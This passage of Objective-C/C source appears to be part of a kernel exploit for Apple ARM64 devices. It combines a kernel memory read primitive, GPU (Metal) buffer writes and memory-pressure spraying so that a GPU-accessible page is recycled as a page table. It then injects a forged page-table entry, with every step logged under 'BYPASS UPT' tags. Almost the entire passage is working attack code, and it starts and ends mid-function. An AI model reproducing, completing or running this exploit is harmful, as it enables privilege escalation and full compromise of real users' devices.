        else if (qs == 3 || qs == 4) ++freeQ;
        else if (qs == 9 || qs == 10) ++active;
        else if (qs == 11 || qs == 12 || qs == 13) ++inactive;
        else if (qs == 7) ++pageout;
        else ++other;
        if (sb < 0 && (wire > 0 || qs == 1 || qs == 2 || qs == 3 || qs == 4 ||
                       qs == 7 || qs == 14)) {
            sb = b; sp = k; sqs = qs; spa = bb->pa[k];
        }
    }
    if (ioplOut) *ioplOut = iopl;
    if (kwOut) *kwOut = kw;
    if (compOut) *compOut = comp;
    if (freeOut) *freeOut = freeQ;
    if (activeOut) *activeOut = active;
    if (inactiveOut) *inactiveOut = inactive;
    if (pageoutOut) *pageoutOut = pageout;
    if (otherOut) *otherOut = other;
    if (sampleBuf) *sampleBuf = sb;
    if (samplePage) *samplePage = sp;
    if (sampleQs) *sampleQs = sqs;
    if (samplePA) *samplePA = spa;
}

static uint64_t UPTFindVAForPT(uint64_t ptPA, uint64_t churnBase,
                               uint64_t churnSize) {
    if (!gProcInfo.valid || !churnBase || !churnSize) return 0;
    const uint64_t step = 32ULL << 20;
    const uint64_t tableMask = 0x0000ffffffffc000ULL;
    const uint64_t winSize = 64ULL << 30;
    uint8_t *l1buf = malloc(16384);
    if (!l1buf) return 0;
    uint64_t found = 0;
    uint64_t end = churnBase + churnSize;
    uint64_t winStart = churnBase & ~(winSize - 1);
    for (uint64_t w = winStart; w < end && !found; w += winSize) {
        uint64_t l1idx = (w >> 36) & 0x7ffULL;
        uint64_t l0e = 0;
        if (!KReadU64(gProcInfo.rootVA + l1idx * 8, &l0e)) break;
        if ((l0e & 3ULL) != 3ULL) continue;
        uint64_t l1PA = l0e & tableMask;
        if (!l1PA || !UPTManagedPA(l1PA)) continue;
        if (!KReadBytes(l1PA + gProcInfo.delta, l1buf, 16384)) continue;
        for (int j = 0; j < 2048; ++j) {
            uint64_t e = 0;
            memcpy(&e, l1buf + (size_t)j * 8, 8);
            if ((e & 3ULL) != 3ULL) continue;
            if ((e & tableMask) != ptPA) continue;
            uint64_t va = w + (uint64_t)j * step;
            if (va < churnBase || va >= end) continue;
            found = va;
            break;
        }
    }
    free(l1buf);
    return found;
}

// GPU read/write/restore test of one page of a buffer (used when a tracked
// page has been recycled as a data page).
static void UPTDoGPUTest(UPTEnv *env, int b, int k, const char *tag,
                         uint64_t vaForLog) {
    UPTBuf *bb = &env->bufs[b];
    size_t off = (size_t)k * env->pageSize;
    uint64_t orig = 0;
    KReadU64(bb->alias[k], &orig);
    NSString *rerr = GPUCopyPooled(env->queue, bb->buf, off,
                                   env->readback, 0, env->pageSize, NULL);
    uint64_t gfirst = rerr ? 0 : ((const uint64_t *)env->readback.contents)[0];
    BypassLog([NSString stringWithFormat:
        @"BYPASS UPT GPUREAD tag=%s buf=%d page=%d va=0x%llx err=%@ gpu=0x%llx kread=0x%llx match=%d",
        tag, b, k, vaForLog, rerr ?: @"none", gfirst, orig,
        gfirst == orig ? 1 : 0]);
    uint64_t *w = (uint64_t *)env->writer.contents;
    for (size_t i = 0; i < env->pageSize / 8; ++i) w[i] = 0xFEEDFACE11110000ULL;
    NSString *werr = GPUCopyPooled(env->queue, env->writer, 0, bb->buf, off,
                                   env->pageSize, NULL);
    uint64_t aw = 0;
    KReadU64(bb->alias[k], &aw);
    BypassLog([NSString stringWithFormat:
        @"BYPASS UPT GPUWRITE tag=%s buf=%d page=%d va=0x%llx err=%@ after=0x%llx match=%d",
        tag, b, k, vaForLog, werr ?: @"none", aw,
        aw == 0xFEEDFACE11110000ULL ? 1 : 0]);
    for (size_t i = 0; i < env->pageSize / 8; ++i) w[i] = 0;
    w[0] = orig;
    NSString *cerr = GPUCopyPooled(env->queue, env->writer, 0, bb->buf, off,
                                   env->pageSize, NULL);
    uint64_t rest = 0;
    KReadU64(bb->alias[k], &rest);
    BypassLog([NSString stringWithFormat:
        @"BYPASS UPT GPURESTORE tag=%s buf=%d page=%d err=%@ restored=%d word=0x%llx",
        tag, b, k, cerr ?: @"none", rest == orig ? 1 : 0, rest]);
}

static void UPTDoPTWriteTest(UPTEnv *env, int b, int k, uint64_t va,
                             uint64_t origPte) {
    const uint64_t step = 32ULL << 20;
    UPTBuf *bb = &env->bufs[b];
    uint64_t blockVA = va & ~(step - 1);
    uint64_t entry0 = 0;
    KReadU64(bb->alias[k], &entry0);
    uint64_t entry = 0;
    KReadU64(bb->alias[k] + 2047ULL * 8, &entry);
    env->ptLanded = YES;
    env->ptBuf = b;
    env->ptPage = k;
    env->ptVA = blockVA;
    env->ptOrig = entry0 ? entry0 : origPte;
    BypassLog([NSString stringWithFormat:
        @"BYPASS UPT PT_PROBE buf=%d page=%d blockVA=0x%llx entry0=0x%llx PTE2047=0x%llx markerValid=%d",
        b, k, blockVA, entry0, entry, env->markerValid ? 1 : 0]);
    if (env->markerValid && UPTIsMarkerPTE(env, entry)) {
        env->pteInjected = YES;
        env->injectBuf = b;
        env->injectPage = k;
        env->injectPTE = entry;
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT PT_MARKER_ALREADY buf=%d page=%d pte=0x%llx",
            b, k, entry]);
        UPTVerifyInjectedPTE(env, "POSTHOC", b, k, blockVA, entry);
        return;
    }
    if (!env->churnBase || va < env->churnBase ||
        va >= env->churnBase + env->churnSize) {
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT PT_POSTHOC_SKIP buf=%d page=%d va=0x%llx reason=not_churn",
            b, k, va]);
        return;
    }
    if (entry != 0) {
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT PT_POSTHOC_SKIP buf=%d page=%d entry2047=0x%llx reason=slot_used",
            b, k, entry]);
        return;
    }
    if (!env->markerValid) {
        BypassLog(@"BYPASS UPT PT_POSTHOC_SKIP reason=no_marker");
        return;
    }
    const uint64_t probe = 0xFEEDFACECAFEBEEFULL;
    BOOL werr = UPTGPUWrite64(env, b, k, 2047ULL * 8, probe);
    uint64_t after = 0;
    KReadU64(bb->alias[k] + 2047ULL * 8, &after);
    BOOL landed = werr && after == probe;
    BypassLog([NSString stringWithFormat:
        @"BYPASS UPT PT_POSTHOC_WRITE buf=%d page=%d blockVA=0x%llx wrote=0x%llx after=0x%llx landed=%d",
        b, k, blockVA, probe, after, landed ? 1 : 0]);
    if (!landed) return;
    env->postHocLanded = YES;
    env->ptWriteLanded = YES;
    if (!UPTLooksLikeLeafPte(entry0)) {
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT PT_INJECT_SKIP buf=%d page=%d entry0=0x%llx reason=not_leaf",
            b, k, entry0]);
        UPTGPUWrite64(env, b, k, 2047ULL * 8, 0);
        return;
    }
    uint64_t vec = (env->markerPA & kUPTPAMask) |
                   (entry0 & 0x31cULL) | 0x0060000000000c43ULL;
    BOOL werr2 = UPTGPUWrite64(env, b, k, 2047ULL * 8, vec);
    uint64_t after2 = 0;
    KReadU64(bb->alias[k] + 2047ULL * 8, &after2);
    BOOL landed2 = werr2 && after2 == vec;
    BypassLog([NSString stringWithFormat:
        @"BYPASS UPT PT_INJECT_GPU_OK buf=%d page=%d vec=0x%llx after=0x%llx landed=%d",
        b, k, vec, after2, landed2 ? 1 : 0]);
    if (!landed2) {
        UPTGPUWrite64(env, b, k, 2047ULL * 8, 0);
        return;
    }
    env->pteInjected = YES;
    env->injectBuf = b;
    env->injectPage = k;
    env->injectPTE = vec;
    UPTVerifyInjectedPTE(env, "POSTHOC", b, k, blockVA, vec);
}

// Scan the actual page-table hierarchy for our mapping range and match its
// leaf-table descriptors against the tracked physical pages.  This catches a
// tracked page that became a leaf table even if its first PTE is zero/odd.
static BOOL UPTCheckMappingLeafTables(UPTEnv *env, uint64_t base, uint64_t size,
                                      const char *tag) {
    if (!gProcInfo.valid || !base || !size) return NO;
    const uint64_t step = 32ULL << 20;
    const uint64_t winSize = 64ULL << 30;
    const uint64_t tableMask = 0x0000ffffffffc000ULL;
    const uint64_t pageMask = 0x3fffULL;
    uint64_t end = base + size;
    if (end < base) return NO;
    uint64_t winStart = base & ~(winSize - 1);
    uint8_t *l1buf = malloc(16384);
    if (!l1buf) return NO;
    BOOL found = NO;
    for (uint64_t w = winStart; w < end && !found; w += winSize) {
        uint64_t l0idx = (w >> 36) & 0x7ffULL;
        uint64_t l0e = 0;
        if (!KReadU64(gProcInfo.rootVA + l0idx * 8, &l0e)) break;
        if ((l0e & 3ULL) != 3ULL) continue;
        uint64_t l1PA = l0e & tableMask;
        if (!l1PA || !UPTManagedPA(l1PA)) continue;
        if (!KReadBytes(l1PA + gProcInfo.delta, l1buf, 16384)) continue;
        for (int j = 0; j < 2048 && !found; ++j) {
            uint64_t e = 0;
            memcpy(&e, l1buf + (size_t)j * 8, 8);
            if ((e & 3ULL) != 3ULL) continue;
            uint64_t tablePA = e & tableMask;
            if (!tablePA) continue;
            uint64_t blockVA = w + (uint64_t)j * step;
            if (blockVA + step <= base || blockVA >= end) continue;
            for (int b = 0; b < env->nbuf && !found; ++b) {
                UPTBuf *bb = &env->bufs[b];
                for (int k = 0; k < UPT_NPAGES; ++k) {
                    if (!bb->havePT[k] || !bb->managed[k] || bb->ptFound) continue;
                    if (bb->pa[k] != tablePA) continue;
                    uint64_t va = base > blockVA ? base : blockVA;
                    va = (va + pageMask) & ~pageMask;
                    if (va < blockVA) va = blockVA;
                    if (va + env->pageSize > blockVA + step || va >= end) continue;
                    BypassPteWalk ww = WalkUserVA(va);
                    if (!ww.ok || (ww.entries[1] & tableMask) != tablePA) continue;
                    bb->ptFound = YES;
                    bb->ptPage = k;
                    BypassVMPage v = ReadVMPage(tablePA);
                    uint8_t qs = v.ok ? (v.raw[0x2a] & 0x0f) : 0xff;
                    uint16_t wire = 0;
                    if (v.ok) memcpy(&wire, v.raw + 0x28, 2);
                    BypassLog([NSString stringWithFormat:
                        @"BYPASS UPT PT_LANDED tag=%s src=L1SCAN buf=%d page=%d pa=0x%llx qs=%u wire=%u va=0x%llx l1e=0x%llx entry0=0x%llx",
                        tag, b, k, tablePA, qs, wire, va, e, ww.leaf]);
                    UPTDoPTWriteTest(env, b, k, va, ww.leaf);
                    found = YES;
                    break;
                }
            }
        }
    }
    free(l1buf);
    return found;
}

static BOOL UPTFastFindLeaf(UPTEnv *env, uint64_t ptPA, uint64_t ptAlias,
                            uint64_t *outVA, uint64_t *outL1E,
                            uint64_t *outLeaf0) {
    if (!env || !gProcInfo.valid || !ptPA || !env->churnBase ||
        !env->churnSize || !env->churnFaultedBlocks) return NO;
    const uint64_t step = 32ULL << 20;
    const uint64_t winSize = 64ULL << 30;
    const uint64_t tableMask = 0x0000ffffffffc000ULL;
    const uint64_t pageMask = 0x3fffULL;
    uint64_t base = env->churnBase;
    uint64_t end = base + env->churnSize;
    if (end < base) return NO;
    uint64_t faulted = env->churnFaultedBlocks * step;
    if (faulted > env->churnSize) faulted = env->churnSize;
    uint64_t fend = base + faulted;
    uint8_t *l1buf = malloc(16384);
    if (!l1buf) return NO;
    BOOL found = NO;
    uint64_t winStart = base & ~(winSize - 1);
    for (uint64_t w = winStart; w < fend && !found; w += winSize) {
        uint64_t l0idx = (w >> 36) & 0x7ffULL;
        uint64_t l0e = 0;
        if (!KReadU64(gProcInfo.rootVA + l0idx * 8, &l0e)) break;
        if ((l0e & 3ULL) != 3ULL) continue;
        uint64_t l1PA = l0e & tableMask;
        if (!l1PA || !UPTManagedPA(l1PA)) continue;
        if (!KReadBytes(l1PA + gProcInfo.delta, l1buf, 16384)) continue;
        for (int j = 0; j < 2048 && !found; ++j) {
            uint64_t e = 0;
            memcpy(&e, l1buf + (size_t)j * 8, 8);
            if ((e & 3ULL) != 3ULL) continue;
            if ((e & tableMask) != ptPA) continue;
            uint64_t blockVA = w + (uint64_t)j * step;
            if (blockVA < base || blockVA >= fend) continue;
            uint64_t va = base > blockVA ? base : blockVA;
            va = (va + pageMask) & ~pageMask;
            if (va < blockVA) va = blockVA;
            if (va >= end) continue;
            uint64_t leaf0 = 0;
            if (ptAlias && KReadU64(ptAlias, &leaf0) && leaf0) {
                if (outVA) *outVA = va;
                if (outL1E) *outL1E = e;
                if (outLeaf0) *outLeaf0 = leaf0;
                found = YES;
            }
        }
    }
    free(l1buf);
    return found;
}

static BOOL UPTCheckAliases(UPTEnv *env, const char *tag) {
    const uint64_t step = 32ULL << 20;
    const uint64_t tableMask = 0x0000ffffffffc000ULL;
    for (int b = 0; b < env->nbuf; ++b) {
        UPTBuf *bb = &env->bufs[b];
        for (int k = 0; k < UPT_NPAGES; ++k) {
            if (!bb->havePT[k]) continue;
            if (!bb->managed[k]) continue; // never read non-managed physical aliases
            if (bb->ptFound) continue;
            uint64_t aw = 0;
            if (!KReadU64(bb->alias[k], &aw)) continue;
            if (aw == bb->canary[k]) continue;
            if (aw == bb->lastWord[k] && bb->aliasAnnounced[k]) continue;
            bb->lastWord[k] = aw;
            bb->aliasAnnounced[k] = YES;

            // Recycled as a sparse churn data page: the first word is the VA.
            if (env->churnBase && env->churnSize &&
                aw >= env->churnBase && aw < env->churnBase + env->churnSize &&
                (((aw - env->churnBase) & (step - 1)) == 0)) {
                ++env->dataLandings;
                BypassLog([NSString stringWithFormat:
                    @"BYPASS UPT DATA_LANDING tag=%s buf=%d page=%d pa=0x%llx va=0x%llx",
                    tag, b, k, bb->pa[k], aw]);
                if (!env->reuseTested && !bb->reuseTested) {
                    env->reuseTested = YES;
                    bb->reuseTested = YES;
                    UPTDoGPUTest(env, b, k, "REUSE", aw);
                }
                int rc = madvise((void *)(uintptr_t)aw, env->pageSize,
                                 MADV_DONTNEED);
                int er = errno;
                BypassLog([NSString stringWithFormat:
                    @"BYPASS UPT DATA_FREE buf=%d page=%d va=0x%llx rc=%d errno=%d",
                    b, k, aw, rc, er]);
                continue;
            }

            // Recycled as a 64MB pressure chunk data page.
            if (((aw >> 60) & 0xfULL) == 0xDULL) {
                uint64_t ci = (aw >> 32) & 0xffffULL;
                uint64_t pi = aw & 0xffffffffULL;
                if (ci < (uint64_t)env->chunkCount &&
                    pi < (uint64_t)env->chunkPages) {
                    uint8_t *cva = env->chunks[ci] + (size_t)pi * env->pageSize;
                    ++env->chunkLandings;
                    BypassLog([NSString stringWithFormat:
                        @"BYPASS UPT CHUNK_LANDING tag=%s buf=%d page=%d pa=0x%llx chunk=%llu pageIdx=%llu va=%p",
                        tag, b, k, bb->pa[k], ci, pi, cva]);
                    if (!env->reuseTested && !bb->reuseTested) {
                        env->reuseTested = YES;
                        bb->reuseTested = YES;
                        UPTDoGPUTest(env, b, k, "REUSE", (uint64_t)cva);
                    }
                    int rc = madvise(cva, env->pageSize, MADV_DONTNEED);
                    int er = errno;
                    BypassLog([NSString stringWithFormat:
                        @"BYPASS UPT CHUNK_FREE buf=%d page=%d va=%p rc=%d errno=%d",
                        b, k, cva, rc, er]);
                    continue;
                }
            }

            // Recycled as a live leaf page-table page: entry 0 is a valid PTE.
            if (UPTLooksLikeLeafPte(aw)) {
                uint64_t dataPA = aw & tableMask;
                uint64_t dataWord = 0;
                if (UPTManagedPA(dataPA)) {
                    KReadU64(dataPA + gProcInfo.delta, &dataWord);
                }
                uint64_t va = 0;
                if (env->churnBase && dataWord >= env->churnBase &&
                    dataWord < env->churnBase + env->churnSize &&
                    (((dataWord - env->churnBase) & (step - 1)) == 0)) {
                    va = dataWord;
                }
                if (!va && (((dataWord >> 60) & 0xfULL) == 0xDULL)) {
                    uint64_t ci = (dataWord >> 32) & 0xffffULL;
                    uint64_t pi = dataWord & 0xffffffffULL;
                    if (ci < (uint64_t)env->chunkCount &&
                        pi < (uint64_t)env->chunkPages) {
                        uint64_t cva = (uint64_t)(uintptr_t)(env->chunks[ci] +
                            (size_t)pi * env->pageSize);
                        BypassPteWalk ww = WalkUserVA(cva);
                        if (ww.ok && (ww.entries[1] & tableMask) == bb->pa[k]) {
                            va = cva;
                        }
                    }
                }
                if (!va) {
                    uint64_t csize = (uint64_t)env->chunkPages * env->pageSize;
                    for (int ci = 0; ci < env->chunkCount && !va; ++ci) {
                        uint64_t cstart = (uint64_t)(uintptr_t)env->chunks[ci];
                        uint64_t cend = cstart + csize;
                        uint64_t cva = cstart & ~(step - 1);
                        for (; cva < cend && !va; cva += step) {
                            BypassPteWalk ww = WalkUserVA(cva);
                            if (ww.ok && (ww.entries[1] & tableMask) == bb->pa[k]) {
                                va = cva;
                            }
                        }
                    }
                }
                if (!va && env->churnBase && env->churnFaultedBlocks) {
                    uint64_t faultedSize = env->churnFaultedBlocks * step;
                    if (faultedSize > env->churnSize)
                        faultedSize = env->churnSize;
                    va = UPTFindVAForPT(bb->pa[k], env->churnBase,
                                        faultedSize);
                }
                if (va) {
                    BypassPteWalk ww = WalkUserVA(va);
                    if (ww.ok && (ww.entries[1] & tableMask) == bb->pa[k]) {
                        bb->ptFound = YES;
                        bb->ptPage = k;
                        BypassVMPage v = ReadVMPage(bb->pa[k]);
                        uint8_t qs = v.ok ? (v.raw[0x2a] & 0xf) : 0xff;
                        uint16_t wire = 0;
                        if (v.ok) memcpy(&wire, v.raw + 0x28, 2);
                        BypassLog([NSString stringWithFormat:
                            @"BYPASS UPT PT_LANDED tag=%s buf=%d page=%d pa=0x%llx qs=%u wire=%u va=0x%llx leaf=0x%llx entry0=0x%llx",
                            tag, b, k, bb->pa[k], qs, wire, va, ww.leaf, aw]);
                        UPTDoPTWriteTest(env, b, k, va, ww.leaf);
                        return YES;
                    }
                }
                BypassLog([NSString stringWithFormat:
                    @"BYPASS UPT PTE_LIKE tag=%s buf=%d page=%d pa=0x%llx word=0x%llx dataPA=0x%llx dataWord=0x%llx foundVA=0x%llx",
                    tag, b, k, bb->pa[k], aw, dataPA, dataWord, va]);
                continue;
            }

            if ((aw & 0xfffULL) == 3ULL && UPTManagedPA(aw & kUPTPAMask)) {
                BypassLog([NSString stringWithFormat:
                    @"BYPASS UPT TABLE_LIKE tag=%s buf=%d page=%d pa=0x%llx word=0x%llx",
                    tag, b, k, bb->pa[k], aw]);
            }
        }
    }
    if (env->churnBase && env->churnSize && env->churnFaultedBlocks) {
        uint64_t faultedSize = env->churnFaultedBlocks * step;
        if (faultedSize > env->churnSize) faultedSize = env->churnSize;
        if (UPTCheckMappingLeafTables(env, env->churnBase, faultedSize, tag)) {
            return YES;
        }
    }
    return NO;
}

static void UPTProbeBigVA(void) {
    const struct { uint64_t size; const char *name; } sizes[] = {
        { 4ULL << 30,  "4GB"  },
        { 16ULL << 30, "16GB" },
        { 64ULL << 30, "64GB" },
        { 256ULL << 30, "256GB" },
        { 512ULL << 30, "512GB" },
        { 1ULL << 40,  "1TB"  },
        { 4ULL << 40,  "4TB"  },
        { 16ULL << 40, "16TB" },
        { 64ULL << 40, "64TB" },
    };
    for (size_t i = 0; i < sizeof(sizes) / sizeof(sizes[0]); ++i) {
        void *p = mmap(NULL, (size_t)sizes[i].size, PROT_NONE,
                       MAP_PRIVATE | MAP_ANON | MAP_NORESERVE, -1, 0);
        if (p == MAP_FAILED) {
            BypassLog([NSString stringWithFormat:
                @"BYPASS UPT VA_CAP size=%s ok=0 errno=%d",
                sizes[i].name, errno]);
        } else {
            BypassLog([NSString stringWithFormat:
                @"BYPASS UPT VA_CAP size=%s ok=1 ptr=%p",
                sizes[i].name, p]);
            munmap(p, (size_t)sizes[i].size);
        }
    }
    const uint64_t hints[] = {
        0x10000000000ULL, 0x40000000000ULL, 0x100000000000ULL,
        0x400000000000ULL, 0x4000000000000ULL
    };
    for (size_t i = 0; i < sizeof(hints) / sizeof(hints[0]); ++i) {
        void *p = mmap((void *)(uintptr_t)hints[i], 64ULL << 30, PROT_NONE,
                       MAP_PRIVATE | MAP_ANON | MAP_NORESERVE, -1, 0);
        if (p == MAP_FAILED) {
            BypassLog([NSString stringWithFormat:
                @"BYPASS UPT VA_HINT hint=0x%llx size=64GB ok=0 errno=%d",
                hints[i], errno]);
        } else {
            BypassLog([NSString stringWithFormat:
                @"BYPASS UPT VA_HINT hint=0x%llx size=64GB ok=1 ptr=%p",
                hints[i], p]);
            munmap(p, 64ULL << 30);
        }
    }
}

static int UPTGPUFillPrivate(id<MTLCommandQueue> queue, id<MTLBuffer> buf) {
    @autoreleasepool {
        id<MTLCommandBuffer> cb = [queue commandBuffer];
        if (!cb) return 0;
        id<MTLBlitCommandEncoder> blit = [cb blitCommandEncoder];
        if (!blit) return 0;
        [blit fillBuffer:buf range:NSMakeRange(0, buf.length) value:0x5A];
        [blit endEncoding];
        [cb commit];
        [cb waitUntilCompleted];
        return (cb.status == MTLCommandBufferStatusCompleted && cb.error == nil)
            ? 1 : 0;
    }
}

static int UPTGPUPrivatePressure(id<MTLDevice> device, id<MTLCommandQueue> queue,
                                 NSMutableArray *gpuKeep, int targetMB,
                                 uint32_t stopFree, int stopMsLevel) {
    const size_t bufSize = 64ULL << 20;
    int allocatedMB = 0;
    int lastLogMB = 0;
    uint32_t freeCount = 0, comp = 0;
    int msLevel = -1, vmPress = -1;
    uint64_t sysFree = 0;
    while (allocatedMB < targetMB) {
        int fillOk = 0;
        @autoreleasepool {
            id<MTLBuffer> pb = [device newBufferWithLength:bufSize
                                                   options:MTLResourceStorageModePrivate];
            if (!pb) {
                BypassLog([NSString stringWithFormat:
                    @"BYPASS UPT GPU_PRESS alloc_fail mb=%d", allocatedMB]);
                break;
            }
            fillOk = UPTGPUFillPrivate(queue, pb);
            [gpuKeep addObject:pb];
        }
        if (!fillOk) {
            BypassLog([NSString stringWithFormat:
                @"BYPASS UPT GPU_PRESS fill_fail mb=%d", allocatedMB]);
            break;
        }
        allocatedMB += 64;
        UPTVmStats(&freeCount, &comp);
        UPTQuerySysMem(&sysFree, &msLevel, &vmPress);
        BOOL low = (freeCount > 0 && freeCount < stopFree) ||
                   (msLevel >= 0 && msLevel <= stopMsLevel);
        if (allocatedMB - lastLogMB >= 256 || low ||
            allocatedMB >= targetMB) {
            lastLogMB = allocatedMB;
            BypassLog([NSString stringWithFormat:
                @"BYPASS UPT GPU_PRESS mb=%d host_free=%u host_comp=%u msLevel=%d",
                allocatedMB, freeCount, comp, msLevel]);
        }
        if (low) break;
    }
    UPTVmStats(&freeCount, &comp);
    UPTQuerySysMem(&sysFree, &msLevel, &vmPress);
    BypassLog([NSString stringWithFormat:
        @"BYPASS UPT GPU_PRESS_DONE mb=%d host_free=%u host_comp=%u msLevel=%d",
        allocatedMB, freeCount, comp, msLevel]);
    return allocatedMB;
}

static BOOL UPTReserveChurn(UPTEnv *env, void **rawOut, size_t *mapSizeOut) {
    const size_t step = 32ULL << 20;
    const size_t churnSizes[] = {
        4ULL << 30, 2ULL << 30, 1ULL << 30
    };
    for (size_t i = 0; i < sizeof(churnSizes) / sizeof(churnSizes[0]); ++i) {
        void *p = mmap(NULL, churnSizes[i] + step, PROT_NONE,
                       MAP_PRIVATE | MAP_ANON | MAP_NORESERVE, -1, 0);
        if (p == MAP_FAILED) {
            BypassLog([NSString stringWithFormat:
                @"BYPASS UPT CHURN_MAP try=%lluGB failed errno=%d",
                (unsigned long long)(churnSizes[i] >> 30), errno]);
            continue;
        }
        uint64_t aligned = ((uint64_t)(uintptr_t)p + step - 1) & ~(step - 1);
        env->churnBase = aligned;
        env->churnSize = churnSizes[i];
        env->churnFaultedBlocks = 0;
        *rawOut = p;
        *mapSizeOut = churnSizes[i] + step;
        static int sChurnMapLogs = 0;
        if (sChurnMapLogs < 8) {
            ++sChurnMapLogs;
            BypassLog([NSString stringWithFormat:
                @"BYPASS UPT CHURN_MAP raw=%p base=0x%llx size=%lluGB prot=none",
                p, aligned, (unsigned long long)(churnSizes[i] >> 30)]);
        }
        return YES;
    }
    return NO;
}

static uint8_t *UPTAllocAlignedChunk(size_t chunkSize, size_t step) {
    (void)step;
    void *p = mmap(NULL, chunkSize, PROT_READ | PROT_WRITE,
                   MAP_PRIVATE | MAP_ANON | MAP_NORESERVE, -1, 0);
    if (p == MAP_FAILED) return NULL;
    return (uint8_t *)p;
}

static void UPTTouchChunk(uint8_t *chunk, size_t chunkPages, size_t pageSize,
                          int ci) {
    for (size_t p = 0; p < chunkPages; ++p) {
        uint64_t *pq = (uint64_t *)(chunk + p * pageSize);
        pq[0] = 0xD000000000000000ULL | ((uint64_t)ci << 32) | (uint64_t)p;
    }
}


#define UPT_CYCLE_OK 0
#define UPT_CYCLE_HIT 1
#define UPT_CYCLE_ERROR -1

static BOOL UPTProcessHits(UPTEnv *env, int *outB, int *outK) {
    if (outB) *outB = -1;
    if (outK) *outK = -1;
    if (!env || !env->sprayHits) return NO;
    __sync_synchronize();
    uint32_t *hits = (uint32_t *)env->sprayHits.contents;
    uint64_t *dataWords = env->sprayDataWords ?
        (uint64_t *)env->sprayDataWords.contents : NULL;
    BOOL raceHit = NO;
    int raceB = -1, raceK = -1;
    int total = env->nbuf * UPT_NPAGES;
    for (int i = 0; i < total; ++i) {
        uint32_t h = hits[i];
        if (!h) continue;
        int b = i / UPT_NPAGES;
        int k = i % UPT_NPAGES;
        if (h == 1u) {
            if (!raceHit) {
                raceHit = YES;
                raceB = b;
                raceK = k;
            }
        } else if (h == 2u && dataWords && env->chunks) {
            uint64_t dw = dataWords[i];
            if (((dw >> 60) & 0xfULL) == 0xDULL) {
                uint64_t ci = (dw >> 32) & 0xffffULL;
                uint64_t pi = dw & 0xffffffffULL;
                if (ci < (uint64_t)env->chunkCount &&
                    pi < (uint64_t)env->chunkPages) {
                    uint8_t *cva = env->chunks[ci] +
                        (size_t)pi * env->pageSize;
                    int rc = madvise(cva, env->pageSize, MADV_DONTNEED);
                    int er = errno;
                    ++env->gpuDataLandings;
                    BypassLog([NSString stringWithFormat:
                        @"BYPASS UPT GPU_DATA_LANDING buf=%d page=%d pa=0x%llx chunk=%llu pageIdx=%llu va=%p rc=%d errno=%d",
                        b, k, env->bufs[b].pa[k], ci, pi, cva, rc, er]);
                }
            }
        }
        hits[i] = 0;
        if (dataWords) dataWords[i] = 0;
    }
    __sync_synchronize();
    if (raceHit) {
        if (outB) *outB = raceB;
        if (outK) *outK = raceK;
    }
    return raceHit;
}

// Fast L1-entry scan (one KRead per 32MB block) instead of reading the whole
// 16KB L1 page through the slow ANE bulk window.
static BOOL UPTFindVAForPTFast(UPTEnv *env, uint64_t ptPA, uint64_t *outVA) {
    if (!env || !ptPA || !outVA) return NO;
    if (!env->churnBase || !env->churnSize || !env->churnFaultedBlocks) return NO;
    if (!gProcInfo.valid) return NO;
    const uint64_t step = 32ULL << 20;
    const uint64_t winSize = 64ULL << 30;
    uint64_t base = env->churnBase;
    uint64_t blocks = env->churnFaultedBlocks;
    uint64_t maxBlocks = env->churnSize / step;
    if (blocks > maxBlocks) blocks = maxBlocks;
    uint64_t curWin = ~0ULL;
    uint64_t curL1VA = 0;
    BOOL haveL1 = NO;
    for (uint64_t b = 0; b < blocks; ++b) {
        uint64_t va = base + b * step;
        uint64_t w = va & ~(winSize - 1);
        if (!haveL1 || w != curWin) {
            curWin = w;
            haveL1 = NO;
            uint64_t l0idx = (w >> 36) & 0x7ffULL;
            uint64_t l0e = 0;
            if (!KReadU64(gProcInfo.rootVA + l0idx * 8, &l0e)) return NO;
            if ((l0e & 3ULL) == 3ULL) {
                uint64_t l1PA = l0e & kUPTPAMask;
                if (l1PA && UPTManagedPA(l1PA)) {
                    curL1VA = l1PA + gProcInfo.delta;
                    haveL1 = YES;
                }
            }
        }
        if (!haveL1) continue;
        uint64_t j = (va >> 25) & 0x7ffULL;
        uint64_t e = 0;
        if (!KReadU64(curL1VA + j * 8ULL, &e)) return NO;
        if ((e & 3ULL) == 3ULL && (e & kUPTPAMask) == ptPA) {
            *outVA = va;
            return YES;
        }
    }
    return NO;
}

static BOOL UPTHandleHit(UPTEnv *env, int hb, int hk) {
    if (!env || hb < 0 || hb >= env->nbuf || hk < 0 || hk >= UPT_NPAGES)
        return NO;
    UPTBuf *bb = &env->bufs[hb];
    uint64_t e0 = 0, e47 = 0;
    KReadU64(bb->alias[hk], &e0);
    for (int tries = 0; tries < 3; ++tries) {
        KReadU64(bb->alias[hk] + 2047ULL * 8, &e47);
        if (UPTIsMarkerPTE(env, e47)) break;
        usleep(5000);
    }
    BypassLog([NSString stringWithFormat:
        @"BYPASS UPT HIT_VERIFY buf=%d page=%d pa=0x%llx entry0=0x%llx entry2047=0x%llx marker=%d",
        hb, hk, bb->pa[hk], e0, e47, UPTIsMarkerPTE(env, e47) ? 1 : 0]);
    if (!UPTIsMarkerPTE(env, e47)) return NO;
    uint64_t blockVA = 0;
    if (!UPTFindVAForPTFast(env, bb->pa[hk], &blockVA)) {
        BypassLog([NSString stringWithFormat:
            @"BYPASS UPT HIT_NO_VA buf=%d page=%d pa=0x%llx",
            hb, hk, bb->pa[hk]]);
        return NO;
    }
    env->ptLanded = YES;
    env->ptWriteLanded = YES;
    env->ptBuf = hb;
    env->ptPage = hk;
    env->ptVA = blockVA;
    env->ptOrig = e0;
    env->pteInjected = YES;
    env->injectBuf = hb;
    env->injectPage = hk;
    env->injectPTE = e47;
    env->injectVA = blockVA + 2047ULL * env->pageSize;
    BypassLog([NSString stringWithFormat:
        @"BYPASS UPT HIT_VA buf=%d page=%d pa=0x%llx blockVA=0x%llx entry0=0x%llx pte=0x%llx",
        hb, hk, bb->pa[hk], blockVA, e0, e47]);
    UPTVerifyInjectedPTE(env, "RACE", hb, hk, blockVA, e47);
    return env->userProof;
}

// Fault all churn blocks once and leave the mapping alive.
static int UPTFaultBlocksOnly(UPTEnv *env, int tag, uint64_t *outFaultUs) {
    if (!env || !env->churnBase || !env->churnSize) return -1;
    const uint64_t step = 32ULL << 20;
    uint64_t totalBlocks = env->churnSize / step;
    uint64_t t0 = NowNs();
    for (uint64_t b = 0; b < totalBlocks; ++b) {
        uint64_t v = env->churnBase + b * step;
        if (env->sharedFd >= 0) {
